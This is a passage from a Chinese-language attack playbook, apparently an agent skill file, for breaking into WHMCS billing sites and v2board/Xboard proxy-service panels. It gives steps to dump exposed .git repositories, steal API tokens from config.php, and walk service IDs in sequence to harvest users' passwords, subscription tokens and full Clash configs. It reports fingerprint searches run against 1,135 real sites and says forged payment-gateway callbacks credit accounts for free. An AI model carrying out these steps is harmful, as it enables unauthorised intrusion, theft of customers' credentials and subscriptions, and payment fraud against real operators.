1. `.git` 逐对象 dump 恢复 8 个文件（`v2board.php` / `hooks.php` / `lib/v2board.php` / `config.php` / `client.tpl` 等）
2. `config.php` → `api_url` + `api_token`
3. `GET {api_url}/v1/whmcs/{server_id}/{service_id}`，header `authorization: <token>`（**裸写，不加 `Bearer`**）
4. 返回 `uuid/passwd/subscribe_token/transfer_enable/expired_at`；`service_id` 线性可遍历
5. `GET {sub_host}/clash/{service_id}/{subscribe_token}/` 拉完整 Clash YAML

### 10.4 实测命中率（先看这个再决定投入）

| 候选池 | 来源 | 真命中 |
|---|---|---|
| 59 | `body="v2board" && body=".git"` | 0 |
| 274 | `body="clientarea.php" && body="机场"` | 0 |
| 802 | `title="V2Board"` | 0 |

**1135 个样本里没有一例同时满足「装了模块 + .git 可读」**。这不是通杀洞，单目标手工打就行，别拿它当批量靶子。

### 10.5 顺产能捞的副产物

- `/resources/sql/install/tblconfiguration.data.sql` 可读 → WHMCS 安装 SQL 残留，明文版本号（实测 7.7.1 / 8.13.3）
- 根目录 `/.git/config` 可读 → 先看 `remote url` 再判断价值，可能是任意开源程序

## 11. 两类目标的打法分界（别混）

同一个老板常同时有 WHMCS 计费站和 v2board 面板，**这是两套系统、两套打法**：

| | WHMCS 计费站 | v2board/Xboard 面板 |
|---|---|---|
| 指纹 | `clientarea.php`、`WHMCSxxxx` cookie、`templates/lagom2` | `/theme/v2board/assets/umi.css`、`window.settings` |
| 核心攻击面 | **支付网关回调**（自研/魔改的经常只判 `sign` 非空） | **JWT 鉴权 + admin_path = `crc32b(APP_KEY)`** |
| 能否白嫖 | 能，回调伪造直接入账（见 §4） | 难，EPay 是正规 `md5(query+key)` 验签，没商户 key 打不动 |
| 进后台 | 找 `$customadminpath`（在 `configuration.php`） | 需 `APP_KEY`，8 位 hex 全量枚举不现实 |
| 详细技能 | 本技能 | `xboard-airport-pentest` |

两条最容易被误判的坑：

1. **WHMCS 侧的「支付方式不可用」不一定是关停**。先确认参数名对不对——v2board 的 `checkout` 读 `method` 而非 `method_id`，传错名一律 500。同理 WHMCS 侧要先看前端真实请求再判定。
2. **v2board 侧的「`/api/v1/user/ticket/save` 原样回显 HTML」只是后端未过滤**，Vue 默认转义，写报告必须标「前端渲染待确认」，别直接当存储型 XSS 已复现。
